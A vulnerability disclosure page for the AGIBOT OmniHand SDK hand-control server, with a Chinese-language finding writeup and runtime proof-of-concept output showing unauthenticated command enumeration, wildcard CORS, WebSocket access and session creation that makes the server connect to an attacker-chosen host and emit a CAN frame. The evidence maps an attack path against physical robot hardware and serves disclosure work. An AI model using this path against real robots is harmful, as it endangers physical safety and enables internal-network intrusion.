# AGIBOT OmniHand REST/WS unauthenticated control + CAN injection (CAN-2026-2043621)

**MITRE CAN:** CAN-2026-2043621
**Evidence date:** 2026-12-12 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror for the original report referenced in the request.  
**Contact:** waterhunter2000@gmail.com

---

## Finding writeup

```
# FINDING-01: AGIBOT OmniHand Server — 无认证机器人手部控制 + 任意 TCP/CAN 注入（CWE-306 + CWE-918）

**状态：MITRE CNA-LR 已受理 — CAN-2026-2043621 submitted（2026-11-16）| 运行时 PoC 完成（无真机，官方二进制直跑）| 查重：NVD "agibot" = 0 条**

## 产品
- AGILINK OmniHand SDK v1.1.11（官方 GitHub AgibotTech/agilink_omnihand_sdk，Mulan PSL v2，2026 维护）
- 提供手部 REST/WebSocket 控制服务器 `omnihand_server`（C++ Crow 框架，默认 `0.0.0.0:8000`）

## 漏洞（全部运行时实测）
1. **无认证**（CWE-306）：`/health`、`/v1/hands`、`/v1/hands/methods?product_type=...`（无需会话即返回完整命令目录，含 `set_all_joint_positions`/`set_all_active_joint_angles` 动作命令）、`/ws` WebSocket（101 Switching Protocols）
2. **任意 TCP 外连 + CAN 帧注入**（CWE-918 类）：`POST /v1/hands` 可创建会话 `conn_method=zlgcan_tcp`, `conn_config.host/port` 由请求方任意指定 —— 实测服务器连接 `127.0.0.1:9999` 并发送 9 字节 CAN 帧 `55 50 06 00 00 02 0b 01 0b`（日志 `[ZLGCAN-WIFI] connected to ...`），即把服务器变成可向任意可达 TCP 端点写 CANFD 帧的网络客户端
3. **CORS 通配**：`Access-Control-Allow-Origin: *` + `Allow-Methods: GET, POST, DELETE` ⇒ 浏览器侧攻击链：操作员访问的任意网页 JS 可直接驱动机器人手部 API

## 影响
- 同一网络内任何未认证端点可枚举并调用灵巧手运动命令（物理安全），或把服务器用作内网 CAN 注入跳板
- CVSS 建议 8.3–9.1（AV:A/AV:N, AC:L, PR:N, UI:N, I:C/I:H/A:H）

## 证据
evidence_20261116.txt（七段运行时抓取+服务器日志+nc 收包 hex）

## 披露
- 厂商：psirt@agibot.com（官方 CVD，scope 明文含灵巧手/主控/中间件）→ 90 天协调
- CVE：智元非 CNA → **MITRE CNA-LR 已提交：CAN-2026-2043621（11-16，门户确认 "submission was successfully updated"；单通道=不再投 VulDB）**
- 证明页：https://github.com/waterhunter2000-svg/vulnerability-reports/issues/11（匿名 200）
- 门户工具与操作实录：`mitre_tools/`（六字段注入 + 真实 Cmd+V + `#post1` 提交 + `#errList` 校验定位）
- 真机补充（用户 136 台 X2 测试资产）：validate_on_robot.sh 只读探针，待有真机时追加
```

## Runtime PoC evidence

```
===== AGIBOT OmniHand Server — runtime PoC evidence (2026-11-16) =====
Server: cpp/bin/omnihand/omnihand_server v1.1.11 (x86-64, official SDK release)
Run: ./omnihand_server --host 0.0.0.0 --port 8000  (defaults; NO hand hardware attached)

--- 1) /health (no auth) ---
{"hands":1,"status":"ok"}
--- 2) /v1/hands list (no auth) ---
[{"capabilities":{"supports_active_joint_angle_cmd":true,"supports_calibration":true,"supports_control_mode":false,"supports_current":true,"supports_current_threshold":true,"supports_fault_state":true,"supports_joint_position_cmd":true,"supports_joint_velocity_cmd":true,"supports_mixed_control":true,"supports_tactile":true,"supports_tactile_3d":false,"supports_temperature":true},"conn_method":"zlgcan_tcp","connection_key":"zlgcan_tcp:127.0.0.1:9999:0:hand_device_id=0","connection_type":"zlgcan_tcp","descriptor":{"dof":10,"product_name":"OmniHand 2025","product_type":"omnihand_2025","supports_left_right":true},"hand_id":1,"hand_side":"left","hand_type":"omnihand_2025","product_type":"omnihand_2025"}]
--- 3) GET /v1/hands/methods?product_type=omnihand_2025 (NO session, NO auth) ---
{
    "commands": [
        {
            "category": "info",
            "name": "get_vendor_info"
        },
        {
            "category": "info",
            "name": "get_device_info"
        },
        {
            "category": "info",
            "name": "get_joint_names"
        },
        {
            "category": "position",
            "name": "get_all_joint_positions"
        },
        {
            "category": "position",
            "name": "get_joint_position",
            "params": [
                "joint_motor_index"
            ]
        },
        {
            "category": "position",
            "name": "set_joint_position",
            "params": [
                "joint_motor_index",
                "posi"
            ]
        },
        {
            "category": "position",
            "name": "set_all_joint_positions",
            "params": [
                "vec_posi"
            ]
        },
--- 4) CORS from attacker origin ---
HTTP/1.1 200 OK
Access-Control-Allow-Origin: *
Access-Control-Allow-Methods: GET, POST, DELETE, OPTIONS
Access-Control-Allow-Headers: Content-Type, Authorization
--- 5) WebSocket /ws handshake (no auth) ---
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=

--- 6) UNAUTH session creation pointing at ARBITRARY TCP host ---
{"already_exists":true,"capabilities":{"supports_active_joint_angle_cmd":true,"supports_calibration":true,"supports_control_mode":false,"supports_current":true,"supports_current_threshold":true,"supports_fault_state":true,"supports_joint_position_cmd":true,"supports_joint_velocity_cmd":true,"supports_mixed_control":true,"supports_tactile":true,"supports_tactile_3d":false,"supports_temperature":true},"conn_method":"zlgcan_tcp","connection_key":"zlgcan_tcp:127.0.0.1:9999:0:hand_device_id=0","connection_type":"zlgcan_tcp","descriptor":{"dof":10,"product_name":"OmniHand 2025","product_type":"omnihand_2025","supports_left_right":true},"hand_id":1,"hand_side":"left","hand_type":"omnihand_2025","product_type":"omnihand_2025"}
--- 7) server log: outbound connect + first CAN frame ---
[ZLGCAN-WIFI] connected to 127.0.0.1:9999 (channel 0)
netcat listener received 9 bytes: 55 50 06 00 00 02 0b 01 0b

===== conclusion =====
Unauthenticated: health, session list, full command catalog (incl. set_all_joint_positions /
set_all_active_joint_angles), session creation with attacker-chosen zlgcan_tcp host:port
(verified outbound connection + CAN frame emission), WebSocket command channel, CORS wildcard.
```
